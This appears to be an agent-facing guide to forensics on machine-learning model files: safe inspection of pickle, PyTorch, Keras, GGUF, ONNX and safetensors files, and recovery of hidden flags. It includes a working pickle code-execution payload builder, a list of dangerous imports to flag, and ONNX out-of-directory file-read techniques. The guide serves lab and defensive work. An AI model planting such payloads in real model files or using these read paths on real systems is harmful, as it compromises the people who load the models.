# Model File Forensics and Unsafe Deserialization

Load when the artifact is a model file (`.pt`, `.pth`, `.ckpt`, `.bin`, `.pkl`, `.joblib`, `.h5`, `.keras`, `.gguf`, `.onnx`, `.safetensors`) and the task is to inspect it safely, recover an embedded secret, or prove a code-execution sink. Never load an untrusted checkpoint in your main environment — inspect bytes first, load only in a throwaway sandbox.

## Format triage by code-execution risk

| Format | Extensions | Load-time code execution |
| --- | --- | --- |
| Pickle | `.pkl`, `.pickle`, `.pt`, `.pth`, `.bin`, `.ckpt`, `.joblib`, `.dill` | Yes — arbitrary, via reducers |
| PyTorch ZIP | `.pt`, `.pth` (ZIP of internal `data.pkl`) | Yes — inner pickle |
| Keras / HDF5 | `.h5`, `.hdf5`, `.keras` | Yes — `Lambda` layers, embedded pickle |
| GGUF | `.gguf` | Template injection (CVE-2024-34359) |
| ONNX | `.onnx` | Path traversal / external-data abuse |
| NumPy | `.npy`, `.npz` | Yes if `allow_pickle=True` |
| Safetensors | `.safetensors` | No — header JSON + raw tensor bytes |

First action: identify the true format, not the extension. `picklescan` and similar tools key off extension and miss a malicious pickle renamed to `.skops`/`.json`/`.keras`. Run `file`, then check magic bytes:
- Pickle protocol 2+ starts with `\x80` followed by the protocol byte.
- PyTorch ZIP / `.keras` / `.npz` start with `PK\x03\x04` (ZIP) — `unzip -l` to list inner members; the dangerous member is `*/data.pkl` or `archive/data.pkl`.
- HDF5 starts with `\x89HDF\r\n\x1a\n`.
- GGUF starts with `GGUF`.
- Safetensors starts with an 8-byte little-endian header length, then JSON.

## Pickle: inspect without executing

Pickle is a stack VM. Reducers (`__reduce__`/`__setstate__`) return `(callable, args)` that run during unpickling, before any weights are touched. Read the opcodes instead of loading:

```bash
python -m pickletools model.pkl          # disassemble opcodes
# or for a PyTorch ZIP:
unzip -o model.pth -d _m && python -m pickletools _m/*/data.pkl
```

Dangerous opcodes/signals to flag: `GLOBAL` / `STACK_GLOBAL` importing `os`, `posix`, `subprocess`, `builtins`, `nt`, `socket`, `runpy`, `pty`; `REDUCE` paired with those; references to `system`, `exec`, `eval`, `__import__`, `Popen`, `getattr`. A clean weights-only pickle imports only `torch`, `collections.OrderedDict`, `numpy`, and tensor rebuild helpers.

Trail of Bits `fickling` gives a verdict and can extract/inject:

```bash
fickling --check-safety model.pkl        # static safety analysis
fickling --trace model.pkl               # show what unpickling would do
```

Scanners for triage (defense-in-depth, each has gaps): `picklescan`, `modelscan` (Protect AI — H5/Pickle/SavedModel), `fickling`.

## Building/recognising a pickle RCE payload

The canonical gadget — recognise it in `pickletools` output, or build it for a lab sink that calls `torch.load`/`pickle.load` on your file:

```python
import os, pickle
class P:
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned",))
pickle.dump(P(), open("payload.pkl", "wb"))
# PyTorch checkpoint variant: place the object under an early-deserialized key
import torch
torch.save({"model_state_dict": P()}, "malicious.ckpt")
```

`weights_only=True` is the modern guard (default in PyTorch ≥2.6) but is not absolute: CVE-2025-32434 bypassed it, and CVE-2026-24747 corrupts memory through `SETITEM`/`SETITEMS` opcodes on non-dict types even under the safe unpickler (fixed in PyTorch 2.10.0). If the challenge pins an old/vulnerable PyTorch, the safe flag is still in scope.

## Other format-specific sinks

- **Keras/HDF5**: a `Lambda` layer stores a serialized Python function executed on model load. Dump the model config (`h5dump`, or `keras` model JSON) and inspect `Lambda` `function` blobs and `config` for marshalled code. Legacy HDF5 Lambda calling `/bin/sh` is a classic PoC.
- **GGUF (CVE-2024-34359)**: chat-template metadata is rendered with Jinja2; `{{ ... }}`/`{% ... %}` in the template means server-side template injection → RCE. Dump metadata with `gguf-dump`/`llama.cpp` tools and inspect `tokenizer.chat_template`.
- **ONNX**: external data can sit in `graph.initializer`, `graph.sparse_initializer[].values/.indices`, `Constant` node attributes (`value`, `sparse_value`) and subgraphs. A default `onnx.load(path)` (`load_external_data=True`) reads the referenced files relative to the model directory — onnx v1.24.0 rejects an absolute `location` and a `..` path that leaves it — then erases the references it resolved (`data_location` back to `DEFAULT`, `external_data` emptied) and never touches the sparse carriers: the inspection itself performs the read and then hides it. onnxruntime < 1.27.0 read `sparse_initializer` external data in the `Graph` constructor, before `ValidateExternalDataPath()` ran, so a crafted model read a file outside the model directory when `InferenceSession()` was created (fixed in 1.27.0, PRs #28408, #28709, #28725). A `location` of `_ORT_MEM_ADDR_` or `_ORT_NATIVE_ENDIAN_MEM_ADDR_` makes onnxruntime copy `dims × element size` bytes from address `offset` by design; from a protobuf model the tags are rejected — on dense initializers already before 1.27.0, on sparse initializers since 1.27.0. Inspect without opening any referenced file:

  ```python
  import onnx
  m = onnx.load(p, load_external_data=False)   # default load reads the files, then clears external_data
  ts = [*onnx.external_data_helper._get_all_tensors(m),   # initializer, attribute t/tensors, subgraphs, functions
        *(t for s in m.graph.sparse_initializer for t in (s.values, s.indices)),
        *(t for n in m.graph.node for a in n.attribute     # Constant sparse_value lives in attribute.sparse_tensor
          if a.type == onnx.AttributeProto.SPARSE_TENSOR for t in (a.sparse_tensor.values, a.sparse_tensor.indices))]
  for t in ts:
      if t.data_location == onnx.TensorProto.EXTERNAL:
          print(t.name, {e.key: e.value for e in t.external_data})
  ```

  Flag every `data_location` other than `DEFAULT`: read the `location` and `offset` keys — either memory tag, an absolute path, anything but a plain file name beside the model, and any external reference in a sparse carrier (the pre-1.27.0 path around validation). Graph-level implants and their detection: [model-attacks.md](model-attacks.md#graph-level-backdoor-in-a-deployed-onnx-llm).
- **Safetensors**: no code path, but the JSON header carries arbitrary `__metadata__` — a frequent hiding spot for flags/keys. Read the header without loading tensors:

```python
import json, struct
with open("model.safetensors","rb") as f:
    n = struct.unpack("<Q", f.read(8))[0]
    print(json.loads(f.read(n)).get("__metadata__"))
```

## Where secrets hide (recover-the-flag tasks)

- Safetensors / GGUF / ONNX metadata fields and tensor names.
- Pickle `STRING`/`SHORT_BINUNICODE` constants — `strings -n 6` plus `pickletools` for context.
- Tensor values themselves: a flag encoded as ASCII bytes in a weight array (`numpy`/`torch` load in sandbox, then `bytes(tensor.flatten().tolist())`).
- HDF5 attributes and dataset names (`h5ls -r`, `h5dump -A`).
- Embedded files in the ZIP container beyond `data.pkl` (configs, `.txt`, polyglot images).

## Validation

A code-execution claim needs a reproduced sink: show the opcode/reducer (or fickling verdict) and the observed effect (file written, callback) when loaded in the sandbox. A recovered-secret claim needs the exact extraction path (field, tensor, opcode offset) replayable from the file alone.
